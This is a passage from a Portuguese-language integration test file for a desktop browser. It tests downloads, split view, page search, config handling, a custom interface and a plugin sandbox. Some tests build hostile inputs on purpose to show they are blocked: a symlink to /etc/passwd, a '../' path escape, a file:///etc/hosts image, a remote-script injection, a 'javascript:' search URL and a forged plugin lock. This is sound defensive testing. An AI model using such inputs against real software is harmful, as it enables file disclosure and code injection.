    ok("download: salva dentro da pasta de downloads, com nome sanitizado e o conteudo certo", baixou && path.dirname(dl.caminho) === dlDir && !/[<>/\\]/.test(dl.nome) && fs.readFileSync(dl.caminho, "utf8") === "ola" && fs.readdirSync(dlDir).length === 1, dl?.nome);
    srv.close(); fechaAba(abaDl.id); await espera(300);

    // ---- divisao de tela: duas paginas lado a lado
    const primeira = abaAtiva(), segunda = novaAba("example.com");
    await ate(() => !segunda.carregando, 6000); ativaAba(primeira.id);
    dividir(segunda.id); await espera(300);
    const bl = primeira.view.getBounds(), br = segunda.view.getBounds();
    ok("divisao: duas paginas lado a lado, sem se sobrepor, ocupando a area toda", naJanela.size === 2 && bl.x < br.x && bl.x + bl.width <= br.x && Math.abs((br.x + br.width) - (bl.x + bl.width + 6 + br.width)) <= 1 && Math.abs(bl.width - br.width) <= 1 && br.x + br.width <= Math.round(area.x + area.width) + 1, `${bl.width}+${br.width}`);
    segunda.view.webContents.emit("focus"); await espera(200);
    ok("divisao: clicar no outro lado o torna a aba ativa, e a divisao continua", ativa === segunda.id && divisao?.ids.length === 2 && naJanela.size === 2);
    await js("document.querySelector('#pill').click()"); await espera(300);
    ok("divisao: a barra de comandos esconde as duas paginas e devolve as duas", naJanela.size === 0 && (await js("document.querySelector('#paleta-q').dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true })); true")) && await ate(() => naJanela.size === 2));
    saiDivisao(); await espera(200);
    ok("divisao: sair deixa so a pagina ativa", naJanela.size === 1 && divisao === null && viewDe(ativa) === [...naJanela][0]);
    dividir(primeira.id); await espera(200); fechaAba(segunda.id); await espera(300);
    ok("divisao: fechar uma das abas desfaz a divisao", divisao === null && naJanela.size === 1);

    // ---- busca na pagina, numa pagina local com "banana" tres vezes
    const srv2 = require("node:http").createServer((_q, r) => { r.writeHead(200, { "content-type": "text/html" }); r.end("<p>banana uva banana pera banana</p>"); });
    await new Promise(r => srv2.listen(0, "127.0.0.1", r));
    const abaBusca = novaAba(`http://127.0.0.1:${srv2.address().port}/`);
    await ate(() => !abaBusca.carregando && abaBusca.titulo !== "Nova aba" || abaBusca.view.webContents.getURL().includes("127.0.0.1"), 5000); await espera(800);
    HANDLERS["buscar-na-pagina"](); await espera(300);
    ok("busca na pagina: Cmd/Ctrl+F abre a barra", await js("!document.querySelector('#busca-pagina').hidden"));
    await js(`(() => { const q = document.querySelector('#busca-q'); q.value = 'banana'; q.dispatchEvent(new Event('input')); })()`);
    const textoBusca = () => js("document.querySelector('#busca-n').textContent");
    ok("busca na pagina: conta os resultados (1/3)", await ate(async () => (await textoBusca()) === "1/3"), await textoBusca());
    await js("document.querySelector('#busca-q').dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true }))");
    ok("busca na pagina: Enter vai ao proximo (2/3)", await ate(async () => (await textoBusca()) === "2/3"), await textoBusca());
    await js("document.querySelector('#busca-q').dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true }))"); await espera(300);
    ok("busca na pagina: Esc fecha a barra", await js("document.querySelector('#busca-pagina').hidden"));
    srv2.close(); fechaAba(abaBusca.id); await espera(300);

    fs.writeFileSync(css, cssOrig + "\n:root { --cor-destaque: #e11d48; }\n");
    ok("estilo recarrega sozinho", await ate(async () => (await js("getComputedStyle(document.documentElement).getPropertyValue('--cor-destaque').trim()")) === "#e11d48"));
    fs.writeFileSync(css, cssOrig);

    fs.writeFileSync(aj, ajOrig.replace('"arc"', '"topo"'));
    ok("layout topo: pagina na esquerda e abaixo da barra", await ate(() => { const b = abaAtiva().view.getBounds(); return b.x < 20 && b.y > 40; }), JSON.stringify(abaAtiva().view.getBounds()));
    fs.writeFileSync(aj, "{ isto nao e json");
    ok("config quebrada: erro na tela, ultimo layout bom mantido", await ate(async () => (await js("!document.querySelector('#erro').hidden")) && cfg.ajustes.abas === "topo" && fs.existsSync(path.join(CONFIG, "erro.txt"))));
    fs.writeFileSync(aj, ajOrig);
    ok("corrigir a config limpa o erro e volta ao layout arc", await ate(() => !fs.existsSync(path.join(CONFIG, "erro.txt")) && cfg.ajustes.abas === "arc" && abaAtiva().view.getBounds().x > 200));

    // ---- guia do agente, --check e saida de emergencia
    const lerCfg = n => fs.readFileSync(path.join(CONFIG, n), "utf8");
    const guia = lerCfg("AGENTS.md");
    ok("guia do agente gerado, com toda acao e campo", LISTA_ACOES.every(a => guia.includes("`" + a + "`")) && Object.keys(CAMPOS_AJUSTES).every(c => guia.includes("`" + c + "`")) && lerCfg("CLAUDE.md").includes("AGENTS.md"));
    ok("esquemas e referencia gerados", JSON.parse(lerCfg("schema/ajustes.schema.json")).properties.abas.enum.includes("arc") && lerCfg("referencia/interface/base.css").includes("--cor-espaco") && fs.existsSync(path.join(CONFIG, "referencia", "interface", "shell.js")) && lerCfg("referencia/nav-api.md").includes("nav.moverAba") && lerCfg("referencia/nav-api.md").includes("nav.aoMudarAbas"));
    ok("todo item de ACOES_DESC tem implementacao", JSON.stringify(Object.keys(HANDLERS).sort()) === JSON.stringify([...LISTA_ACOES].sort()));
    fs.writeFileSync(css, "/* meu estilo */\n"); semeia();
    ok("semear nunca sobrescreve o que o usuario editou", lerCfg("estilo.css") === "/* meu estilo */\n");
    const roda = () => require("node:child_process").spawnSync(process.execPath, [__dirname, "--check"], { env: { ...process.env, NAVEGADOR_HOME: CONFIG }, encoding: "utf8", timeout: 30000 });
    const certo = roda(); fs.writeFileSync(aj, '{ "abas": "arc", "busca": "javascript:%s", "inicio": "https://a.com" }'); const errado = roda();
    ok("--check: 0 com config certa, 1 e a causa com config errada", certo.status === 0 && errado.status === 1 && /busca/.test(errado.stdout), `${certo.status}/${errado.status}`);
    fs.writeFileSync(aj, "{ quebrado"); await ate(() => fs.existsSync(path.join(CONFIG, "erro.txt")));
    repoeConfig();   // o mesmo que a tecla de emergencia
    const guardou = fs.readdirSync(CONFIG).some(n => /^ajustes\.json\.reset-\d+$/.test(n));
    ok("emergencia: guarda a config quebrada e volta ao padrao", guardou && checaConfig(CONFIG).length === 0 && !fs.existsSync(path.join(CONFIG, "erro.txt")) && cfg.ajustes.abas === "arc");
    ok("tecla de emergencia nao pode ser remapeada", validaTeclas({ [TECLA_EMERGENCIA]: "nova-aba" }) !== null);

    // ---- ATUALIZACAO: simula o que acontece quando uma versao nova inicia. Nada do usuario pode ser tocado.
    const meuAj = JSON.stringify({ abas: "arc", busca: "https://duckduckgo.com/?q=%s", inicio: "https://duckduckgo.com" });   // arquivo antigo: sem os campos novos
    fs.writeFileSync(css, "/* meu estilo */\n"); fs.writeFileSync(aj, meuAj);
    fs.writeFileSync(path.join(CONFIG, "teclas.json"), JSON.stringify({ "CommandOrControl+T": "paleta-nova-aba" }));   // sem a maioria dos atalhos
    fs.writeFileSync(path.join(CONFIG, "minhas-instrucoes.md"), "Prefiro tudo em português.\n");
    const arqsUsuario = ["estilo.css", "ajustes.json", "teclas.json", "minhas-instrucoes.md"], fotoUsuario = () => arqsUsuario.map(lerCfg).join("\u0001");
    const fotoAntes = fotoUsuario();
    semeia(); escreveGuia();   // o que uma versao nova faz ao iniciar
    ok("atualizacao: nenhum arquivo do usuario e tocado (nem reescrito, nem recolocado)", fotoUsuario() === fotoAntes);
    ok("atualizacao: campo novo de ajustes vale com o padrao sem reescrever o arquivo", await ate(() => cfg.ajustes?.dormir_apos_min === 30 && cfg.ajustes.historico === true && cfg.ajustes.tema === "escuro") && lerCfg("ajustes.json") === meuAj);
    const guia2 = lerCfg("AGENTS.md");
    ok("atualizacao: o guia lista os atalhos novos que a pessoa nao tem e cita as instrucoes dela", guia2.includes("Atalhos padrão que esta pessoa ainda não tem") && guia2.includes("`buscar-na-pagina`") && guia2.includes("`marcar-pagina`") && guia2.includes("minhas-instrucoes.md"));

    // ---- INTERFACE CLONADA: do usuario, nunca atualizada, recarrega ao editar, sem rede, com fallback
    clonaInterface();
    const clone = DIR_INTERFACE(), fotoClone = () => fs.readdirSync(clone).sort().map(n => n + ":" + fs.readFileSync(path.join(clone, n), "utf8")).join("\u0001");
    ok("clonar: copia a interface e registra a API e a versao", fs.existsSync(path.join(clone, "shell.js")) && JSON.parse(lerCfg("interface/interface.json")).api === API_INTERFACE && !!JSON.parse(lerCfg("interface/interface.json")).clonadoDe?.versao);
    let recusou = false; try { clonaInterface(); } catch { recusou = true; }
    ok("clonar: nunca sobrescreve um clone que ja existe", recusou);
    fs.appendFileSync(path.join(clone, "shell.js"), "\ndocument.body.dataset.meu = 'sim';\n");   // o usuario (ou a IA dele) edita o clone
    ok("interface do usuario: e carregada, o codigo dela roda e recarrega sozinha ao editar", await ate(async () => win.webContents.getURL().includes("/interface/index.html") && (await js("document.body.dataset.meu")) === "sim", 10000));
    await js("document.querySelector('#pill').click()"); await espera(300);
    ok("interface do usuario: continua funcional (barra de comandos abre e fecha)", (await js("!document.querySelector('#paleta').hidden")) && (await js("document.querySelector('#paleta-q').dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true })); true")) && await ate(() => naJanela.size >= 1));
    // ---- PERSONALIZAR: SVG e GIF por data:, animacao em CSS, cores; e imagem de ARQUIVO so com a CSP do clone editada
    const estiloArq = path.join(CONFIG, "estilo.css"), estiloOrig = fs.readFileSync(estiloArq, "utf8");
    const SVG_URL = "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='4' height='4'%3E%3Crect width='4' height='4' fill='red'/%3E%3C/svg%3E", GIF_B64 = "R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7";
    await js("window.__violacoes = []; document.addEventListener('securitypolicyviolation', e => window.__violacoes.push(e.violatedDirective + ' ' + e.blockedURI.slice(0, 30)))");
    await js("(() => { const d = document.createElement('div'); d.id = 'sonda-estilo'; d.style.cssText = 'position:fixed;left:0;top:0;width:20px;height:20px;pointer-events:none'; document.body.append(d); })()");
    fs.writeFileSync(estiloArq, `:root { --cor-destaque: #ff00aa; --fundo: #101820; }\n#sonda-estilo { background: url("${SVG_URL}"), url(data:image/gif;base64,${GIF_B64}); animation: pisca 1s infinite; }\n@keyframes pisca { from { opacity: .2 } to { opacity: 1 } }\n#sonda-estilo::after { content: ""; display: block; width: 4px; height: 4px; background-image: url("file:///etc/hosts"); }\n`);
    await ate(async () => (await js("getComputedStyle(document.documentElement).getPropertyValue('--cor-destaque').trim()")) === "#ff00aa", 6000); await espera(600);
    const prova = await js("(async () => { const el = document.getElementById('sonda-estilo'), cs = getComputedStyle(el); const carrega = u => new Promise(ok => { const i = new Image(); i.onload = () => ok(i.naturalWidth); i.onerror = () => ok(0); i.src = u; }); return { cor: getComputedStyle(document.documentElement).getPropertyValue('--cor-destaque').trim(), fundo: getComputedStyle(document.documentElement).getPropertyValue('--fundo').trim(), bg: cs.backgroundImage.includes('data:image/svg+xml') && cs.backgroundImage.includes('data:image/gif'), anim: el.getAnimations().length, svgW: await carrega(" + JSON.stringify(SVG_URL) + "), gifW: await carrega('data:image/gif;base64," + GIF_B64 + "'), viol: window.__violacoes.slice() }; })()");
    ok("personalizar: cores (variaveis CSS) mudam a interface ao vivo", prova.cor === "#ff00aa" && prova.fundo === "#101820", JSON.stringify(prova));
    ok("personalizar: SVG e GIF por data: no estilo.css sao aceitos (a imagem decodifica) e a animacao @keyframes roda", prova.bg && prova.svgW === 4 && prova.gifW === 1 && prova.anim >= 1 && !prova.viol.some(v => v.includes("data:")), JSON.stringify(prova));
    ok("personalizar: imagem por ARQUIVO (file:) no estilo.css da interface padrao e BLOQUEADA pela CSP (img-src data:)", prova.viol.some(v => /^img-src file/.test(v)), JSON.stringify(prova.viol));
    fs.writeFileSync(estiloArq, estiloOrig);
    const idxC = path.join(clone, "index.html"), idxOrig = fs.readFileSync(idxC, "utf8");
    fs.writeFileSync(path.join(clone, "logo.gif"), Buffer.from(GIF_B64, "base64"));
    const comImg = idxOrig.replace("</body>", '<img id="logo-teste" src="logo.gif" alt="" style="position:fixed;left:0;bottom:0;width:8px;height:8px"></body>');
    fs.writeFileSync(idxC, comImg);
    const larguraLogo = () => js("(() => { const i = document.getElementById('logo-teste'); return i ? (i.complete ? i.naturalWidth : -1) : -2; })()");
    await ate(async () => (await js("!!document.getElementById('logo-teste')")) === true, 10000); await espera(500);
    ok("personalizar: no clone, uma imagem local (logo.gif) NAO carrega com a CSP original", (await larguraLogo()) === 0);
    fs.writeFileSync(idxC, comImg.replace(/img-src data:/, "img-src data: file:"));
    await ate(async () => (await larguraLogo()) === 1, 10000);
    ok("personalizar: no clone, depois de editar a CSP para aceitar file:, o logo.gif local carrega (so depois dessa edicao propositada)", (await larguraLogo()) === 1 && /img-src data: file:/.test(fs.readFileSync(idxC, "utf8")));
    fs.writeFileSync(idxC, idxOrig); fs.rmSync(path.join(clone, "logo.gif"), { force: true }); await ate(async () => (await js("!document.getElementById('logo-teste')")) === true, 10000);
    // sem rede: tira a CSP do clone (como um clone mal feito faria) e tenta carregar um script de fora
    let acessosSrv4 = 0; const srv4 = require("node:http").createServer((_q, r) => { acessosSrv4++; r.writeHead(200, { "content-type": "application/javascript" }); r.end("window.pwned = 1;"); });
    await new Promise(r => srv4.listen(0, "127.0.0.1", r));
    const idx = path.join(clone, "index.html"); fs.writeFileSync(idx, fs.readFileSync(idx, "utf8").replace(/<meta http-equiv="Content-Security-Policy"[^>]*>\s*/, ""));
    await ate(async () => (await js("document.querySelectorAll('meta[http-equiv]').length")) === 0, 10000);
    const rede = await js(`new Promise(r => { const s = document.createElement('script'); s.src = 'http://127.0.0.1:${srv4.address().port}/x.js'; s.onload = () => r('rodou'); s.onerror = () => r('bloqueado'); document.head.append(s); })`);
    const rede2 = await js(`new Promise(r => { const i = new Image(); i.onload = () => r('carregou'); i.onerror = () => r('bloqueado'); i.src = 'http://127.0.0.1:${srv4.address().port}/i.png'; })`);
    ok("interface: mesmo sem CSP, nao carrega codigo nem imagem da rede (o servidor nem e contatado)", rede === "bloqueado" && rede2 === "bloqueado" && (await js("window.pwned")) === undefined && acessosSrv4 === 0, `${rede}/${rede2}/${acessosSrv4} acessos`);
    srv4.close();
    // API incompativel: volta a padrao, avisa, e NAO toca no clone
    const fotoEditado = fotoClone(), manifesto = path.join(clone, "interface.json");
    fs.writeFileSync(manifesto, JSON.stringify({ api: API_INTERFACE + 1 })); const fotoComApiErrada = fotoClone();
    ok("API incompativel: usa a interface padrao e mostra o aviso", await ate(async () => !win.webContents.getURL().includes("/interface/index.html") && (await js("!document.querySelector('#erro').hidden && /API/.test(document.querySelector('#erro').textContent)")), 10000));
    ok("API incompativel: a pasta do usuario fica exatamente como estava", fotoClone() === fotoComApiErrada && fotoEditado !== undefined);
    // emergencia: o clone vai de lado e a padrao volta
    repoeConfig();
    ok("emergencia: o clone e guardado de lado (interface.reset-*), nada e apagado, e a padrao volta", fs.readdirSync(CONFIG).some(n => /^interface\.reset-\d+$/.test(n)) && !fs.existsSync(clone) && await ate(async () => win.webContents.getURL().includes("/shell/index.html") && (await js("typeof nav")) === "object", 10000));
    fs.rmSync(path.join(CONFIG, "minhas-instrucoes.md"), { force: true });

    // ================= PLUGINS (fase 3): instalar com revisao, permissao, isolamento, adulteracao, atualizacao, remocao
    const cp = require("node:child_process"), exe = path.join(__dirname, "exemplos", "plugins");
    const quarentenas = () => fs.readdirSync(os.tmpdir()).filter(n => n.startsWith("navegador-quarentena-")).length, q0 = quarentenas();
    const mkTmp = () => fs.mkdtempSync(path.join(os.tmpdir(), "navegador-tplug-"));
    const copiaPasta = (de, para) => { fs.mkdirSync(para, { recursive: true }); for (const e of fs.readdirSync(de, { withFileTypes: true })) e.isDirectory() ? copiaPasta(path.join(de, e.name), path.join(para, e.name)) : fs.copyFileSync(path.join(de, e.name), path.join(para, e.name)); };
    const cssVar = nome => js(`getComputedStyle(document.documentElement).getPropertyValue('${nome}').trim()`);
    const rejeita = async fn => { try { await fn(); return null; } catch (e) { return e.message; } };

    // ---- revisar nao instala; instalar copia, trava o hash e as permissoes aprovadas
    const rTema = await plugins.preparar(path.join(exe, "tema-grafite"));
    ok("plugins: a revisao mostra manifesto, permissao de nivel ALTO, e nada foi instalado", rTema.tipo === "novo" && rTema.manifesto.id === "tema-grafite" && rTema.nivel === "alto" && rTema.permissoes[0].nome === "interface.estilo" && rTema.commit === null
      && !fs.existsSync(path.join(CONFIG, "plugins", "tema-grafite")) && Object.keys(plugins.lock.plugins).length === 0);
    plugins.instala(rTema.id);
    const lTema = plugins.lock.plugins["tema-grafite"];
    ok("plugins: instalar copia os arquivos e grava o lock (hash, permissoes aprovadas, arquivo a arquivo)", fs.existsSync(path.join(CONFIG, "plugins", "tema-grafite", "estilo.css")) && /^[0-9a-f]{64}$/.test(lTema.hash) && lTema.aprovadas.join() === "interface.estilo" && Object.keys(lTema.arquivos).length === 2 && quarentenas() === q0);
    ok("plugins: o tema vale na interface", await ate(async () => (await cssVar("--plugin-grafite")) === "sim", 6000));
    fs.writeFileSync(css, ":root { --cor-destaque: #123456; }\n");
    ok("plugins: o estilo.css da PESSOA vence o do plugin", await ate(async () => (await cssVar("--cor-destaque")) === "#123456", 6000) && (await cssVar("--plugin-grafite")) === "sim");
    fs.writeFileSync(css, cssOrig);

    // ---- git de verdade (repositorio local): commit exato, sem .git copiado, protocolos restritos
    const repo = mkTmp(); copiaPasta(path.join(exe, "atalhos-web"), repo);
    const git = (...a) => cp.execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@t", ...a], { cwd: repo, encoding: "utf8" }).trim();
    git("init", "-q"); git("add", "."); git("commit", "-q", "-m", "plugin"); const sha = git("rev-parse", "HEAD");
    const rGit = await plugins.preparar(pathToFileURL(repo).href);
    ok("plugins: instalar por git trava o commit exato e nao leva o .git", rGit.commit === sha && rGit.manifesto.id === "atalhos-web" && rGit.nivel === "medio" && !rGit.lista.some(f => f.startsWith(".git")));
    plugins.instala(rGit.id);
    ok("plugins: o lock guarda o commit, e a pasta instalada nao tem .git", plugins.lock.plugins["atalhos-web"].commit === sha && !fs.existsSync(path.join(CONFIG, "plugins", "atalhos-web", ".git")));
    const msgErroGit = await rejeita(() => plugins.preparar("http://github.com/a/b")), msgSsh = await rejeita(() => plugins.preparar("ssh://git@github.com/a/b"));
    ok("plugins: origem insegura e recusada antes de qualquer rede", /origem inválida/.test(msgErroGit || "") && /origem inválida/.test(msgSsh || ""));

    // ---- comandos: aparecem na barra, rodam isolados, e a mensagem sempre leva o nome do plugin
    ok("plugins: os comandos aparecem na lista da barra de comandos", (await js("nav.comandosPlugins()")).some(c => c.plugin === "atalhos-web" && c.titulo === "Abrir o Hacker News"));
    const n0 = abas.length;
    const rAbrir = await js("nav.executarComando('atalhos-web', 'abrir-hn')");
    ok("plugins: um comando com a permissao abas.controlar abre a aba", rAbrir.ok && await ate(() => abas.length === n0 + 1 && abas.at(-1).url.startsWith("https://news.ycombinator.com"), 8000));
    await js("nav.executarComando('atalhos-web', 'titulo-aba')");
    ok("plugins: a mensagem aparece COM o nome do plugin na frente", await ate(async () => { const t = await js("document.querySelector('#aviso-plugin').textContent"); return t.startsWith("[Atalhos Web]") && t.includes("news.ycombinator.com"); }, 8000));
    ok("aviso: aparece DENTRO da barra lateral (nao atras da pagina) e nao intercepta cliques", await js("(() => { const a = document.querySelector('#aviso-plugin'), r = a.getBoundingClientRect(), l = document.querySelector('#lateral').getBoundingClientRect(); return !a.hidden && r.left >= l.left && r.right <= l.right && r.top < 120 && getComputedStyle(a).pointerEvents === 'none'; })()"));
    fechaAba(abas.at(-1).id); await espera(300);

    // ---- isolamento e permissao: um plugin que so tem "comandos" tenta tudo
    let acessos = 0; const srvP = require("node:http").createServer((_q, r) => { acessos++; r.end("x"); }); await new Promise(r => srvP.listen(0, "127.0.0.1", r));
    const fonteSonda = mkTmp();
    fs.writeFileSync(path.join(fonteSonda, "plugin.json"), JSON.stringify({ api: 0, id: "sonda", nome: "Sonda", versao: "1.0.0", licenca: "MIT", autor: "teste", permissoes: ["comandos"], codigo: "c.js", comandos: [{ id: "sondar", titulo: "Sondar" }] }));
    fs.writeFileSync(path.join(fonteSonda, "c.js"), `plugin.aoComando(async () => { const r = { req: typeof require, proc: typeof process, fs: typeof window.fs };
      try { await fetch("http://127.0.0.1:${srvP.address().port}/x"); r.rede = "liberou"; } catch { r.rede = "bloqueado"; }
      try { await plugin.abas.abrir("https://example.com"); r.abrir = "liberou"; } catch { r.abrir = "negado"; }
      try { await plugin.abas.ativa(); r.ler = "liberou"; } catch { r.ler = "negado"; }
      await plugin.mensagem("SONDA " + JSON.stringify(r)); });`);
    plugins.instala((await plugins.preparar(fonteSonda)).id);
    const nAntes = abas.length;
    await js("nav.executarComando('sonda', 'sondar')");
    const sonda = await ate(async () => (await js("document.querySelector('#aviso-plugin').textContent")).includes("SONDA {"), 10000) ? JSON.parse((await js("document.querySelector('#aviso-plugin').textContent")).replace(/^.*SONDA /, "")) : null;
    ok("plugins: o codigo roda isolado (sem Node, sem arquivos) e SEM REDE (o servidor nem e contatado)", !!sonda && sonda.req === "undefined" && sonda.proc === "undefined" && sonda.fs === "undefined" && sonda.rede === "bloqueado" && acessos === 0, JSON.stringify(sonda) + ` ${acessos} acessos`);
    ok("plugins: sem a permissao aprovada, a API recusa (nao abre aba, nao le a aba)", !!sonda && sonda.abrir === "negado" && sonda.ler === "negado" && abas.length === nAntes);
    srvP.close();

    // ---- adulteracao: mexer num arquivo depois da aprovacao DESLIGA o plugin ate a pessoa revisar
    const arqCmd = path.join(CONFIG, "plugins", "atalhos-web", "comandos.js"); fs.appendFileSync(arqCmd, "\n// alterado depois da aprovacao\n");
    ok("plugins: editar um plugin instalado o desliga (status alterado, comandos somem)", await ate(async () => plugins.instalados.get("atalhos-web").status === "alterado" && !(await js("nav.comandosPlugins()")).some(c => c.plugin === "atalhos-web"), 8000));
    const rNao = await js("nav.executarComando('atalhos-web', 'abrir-hn')");
    ok("plugins: um plugin alterado nao executa nada", rNao.ok === false);
    const rRev = await plugins.acao.revisar("atalhos-web");
    ok("plugins: a revisao mostra exatamente o arquivo que mudou", rRev.diff.alterados.join() === "comandos.js" && rRev.diff.permissoesNovas.length === 0);
    plugins.instala(rRev.id);
    ok("plugins: depois de revisado e aprovado, o plugin volta", await ate(async () => plugins.instalados.get("atalhos-web").status === "ok" && (await js("nav.comandosPlugins()")).some(c => c.plugin === "atalhos-web"), 8000));

    // ---- atualizacao: permissao nova aparece em destaque, recusar nao muda nada, aceitar guarda a versao antiga de lado
    fs.writeFileSync(path.join(fonteSonda, "plugin.json"), JSON.stringify({ api: 0, id: "sonda", nome: "Sonda", versao: "1.1.0", licenca: "MIT", autor: "teste", permissoes: ["comandos", "abas.ler"], codigo: "c.js", comandos: [{ id: "sondar", titulo: "Sondar" }] }));
    const rAtu = await plugins.acao.atualizar("sonda");
    ok("plugins: a atualizacao mostra a permissao NOVA e a versao", rAtu.tipo === "atualizacao" && rAtu.diff.permissoesNovas.join() === "abas.ler" && rAtu.diff.versao.de === "1.0.0" && rAtu.diff.versao.para === "1.1.0");
    plugins.descarta(rAtu.id);
    ok("plugins: recusar a atualizacao nao muda nada (lock, versao e permissoes)", plugins.lock.plugins.sonda.versao === "1.0.0" && plugins.lock.plugins.sonda.aprovadas.join() === "comandos" && quarentenas() === q0);
    plugins.instala((await plugins.acao.atualizar("sonda")).id);
    ok("plugins: aceitar atualiza versao e permissoes, e a versao antiga vai para .removidos", plugins.lock.plugins.sonda.versao === "1.1.0" && plugins.lock.plugins.sonda.aprovadas.join() === "comandos,abas.ler" && fs.readdirSync(plugins.REMOVIDOS).some(n => n.startsWith("sonda-")));

    // ---- plugins hostis: link simbolico, caminho que foge da pasta, tamanho
    const hostil = mkTmp(); copiaPasta(path.join(exe, "tema-grafite"), hostil); fs.symlinkSync("/etc/passwd", path.join(hostil, "link.css"));
    const mLink = await rejeita(() => plugins.preparar(hostil));
    const hostil2 = mkTmp(); copiaPasta(path.join(exe, "tema-grafite"), hostil2); const man2 = JSON.parse(fs.readFileSync(path.join(hostil2, "plugin.json"), "utf8")); man2.estilo = "../fora.css"; fs.writeFileSync(path.join(hostil2, "plugin.json"), JSON.stringify(man2));
    const mFuga = await rejeita(() => plugins.preparar(hostil2));
    const grande = mkTmp(); copiaPasta(path.join(exe, "tema-grafite"), grande); for (let i = 0; i < 201; i++) fs.writeFileSync(path.join(grande, `f${i}.txt`), "x");
    const mGrande = await rejeita(() => plugins.preparar(grande));
    ok("plugins: link simbolico, caminho que foge da pasta e excesso de arquivos sao recusados, sem sobrar quarentena", /link simbólico/.test(mLink || "") && /estilo/.test(mFuga || "") && /limite/.test(mGrande || "") && quarentenas() === q0);

    // ---- o painel de revisao de verdade (o clique e da pessoa): cancelar nao instala, instalar instala
    const copiaTema = mkTmp(); copiaPasta(path.join(exe, "tema-grafite"), copiaTema);
    const man3 = JSON.parse(fs.readFileSync(path.join(copiaTema, "plugin.json"), "utf8")); man3.id = "tema-do-painel"; man3.nome = "Tema do Painel"; fs.writeFileSync(path.join(copiaTema, "plugin.json"), JSON.stringify(man3));
    const abreViaPaleta = async origem => { HANDLERS["instalar-plugin"](); await espera(500); await js(`(() => { const q = document.querySelector('#paleta-q'); q.value = ${JSON.stringify(origem)}; q.dispatchEvent(new Event('input')); q.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true })); })()`); };
    await abreViaPaleta(copiaTema);   // o caminho real: barra de comandos > "Instalar plugin…" > colar > Enter
    ok("plugins: o painel de revisao mostra o nome, a permissao ALTO e avisa que nada foi instalado", await ate(async () => await js("!document.querySelector('#revisao').hidden"), 5000) && (await js("document.querySelector('#revisao-titulo').textContent")).includes("Tema do Painel") && (await js("document.querySelector('#revisao-corpo').textContent")).includes("ALTO") && (await js("document.querySelector('#revisao-corpo').textContent")).includes("Nada foi instalado"));
    await js("document.querySelector('#revisao-nao').click()"); await espera(500);
    ok("plugins: Cancelar no painel nao instala nada e fecha a quarentena", !plugins.lock.plugins["tema-do-painel"] && (await js("document.querySelector('#revisao').hidden")) && quarentenas() === q0);
    await abreViaPaleta(copiaTema);
    await ate(async () => await js("!document.querySelector('#revisao').hidden"), 5000); await js("document.querySelector('#revisao-sim').click()");
    ok("plugins: Instalar no painel instala", await ate(() => !!plugins.lock.plugins["tema-do-painel"], 5000));

    // ---- FORJA: um agente que escreve na pasta de config edita o plugin, RECALCULA o hash e acrescenta uma permissao no lock. Sem a chave (que fica fora da pasta), nada vale.
    const PL = require("./plugins.js");
    const dirSonda = path.join(CONFIG, "plugins", "sonda"); fs.appendFileSync(path.join(dirSonda, "c.js"), "\n// codigo acrescentado pelo atacante\n");
    const entradas = fs.readdirSync(dirSonda).map(rel => ({ rel, sha256: PL.hashArquivo(fs.readFileSync(path.join(dirSonda, rel))) }));
    const lockCru = JSON.parse(fs.readFileSync(plugins.ARQ_LOCK, "utf8"));
    lockCru.plugins.sonda.hash = PL.hashConteudo(entradas); lockCru.plugins.sonda.aprovadas = [...lockCru.plugins.sonda.aprovadas, "abas.controlar"]; lockCru.plugins.sonda.arquivos = Object.fromEntries(entradas.map(e => [e.rel, e.sha256]));
    fs.writeFileSync(plugins.ARQ_LOCK, JSON.stringify(lockCru, null, 2));   // hash CERTO e permissao nova, mas com o selo antigo (o atacante nao tem a chave)
    plugins.carregaTodos();
    const rForja = await js("nav.executarComando('sonda', 'sondar')");
    ok("forja do lock: com o hash recalculado e uma permissao acrescentada, mas sem a chave, NADA do lock vale (todos os plugins desligados)", [...plugins.instalados.values()].every(i => i.status === "alterado") && rForja.ok === false && !(await js("nav.comandosPlugins()")).some(c => c.plugin === "sonda"));
    const rSemSelo = JSON.parse(fs.readFileSync(plugins.ARQ_LOCK, "utf8")); delete rSemSelo.selo; fs.writeFileSync(plugins.ARQ_LOCK, JSON.stringify(rSemSelo)); plugins.carregaTodos();
    ok("forja do lock: apagar o selo tambem nao ajuda", [...plugins.instalados.values()].every(i => i.status === "alterado"));
    plugins.instala((await plugins.acao.revisar("sonda")).id);   // a pessoa revisa e aprova DE NOVO o que esta na pasta: so entao volta (as permissoes vem do manifesto, nao do lock forjado)
    ok("forja do lock: aprovar um plugin nao abencoa os outros de um lock nao confiavel; o aprovado volta com as permissoes do MANIFESTO", plugins.instalados.get("sonda").status === "ok" && plugins.lock.plugins.sonda.aprovadas.join() === "comandos,abas.ler" && plugins.instalados.get("atalhos-web").status === "alterado" && plugins.lock.plugins["atalhos-web"].aprovadas.length === 0);
    plugins.instala((await plugins.acao.revisar("atalhos-web")).id);
    ok("forja do lock: revisado cada um, tudo volta ao normal", plugins.instalados.get("atalhos-web").status === "ok" && (await js("nav.comandosPlugins()")).some(c => c.plugin === "atalhos-web"));

    // ---- depois de instalar, a pessoa SABE o que foi, como usar e onde esta (antes o aviso so dizia "instalado")
    const copiaCmd = mkTmp(); copiaPasta(path.join(exe, "atalhos-web"), copiaCmd);
    const man4 = JSON.parse(fs.readFileSync(path.join(copiaCmd, "plugin.json"), "utf8")); man4.id = "atalhos-do-painel"; man4.nome = "Atalhos do Painel"; fs.writeFileSync(path.join(copiaCmd, "plugin.json"), JSON.stringify(man4));
    await js("document.querySelector('#aviso-plugin').hidden = true");
    await abreViaPaleta(copiaCmd); await ate(async () => await js("!document.querySelector('#revisao').hidden"), 8000); await js("document.querySelector('#revisao-sim').click()");
    const pastaNova = path.join(CONFIG, "plugins", "atalhos-do-painel");
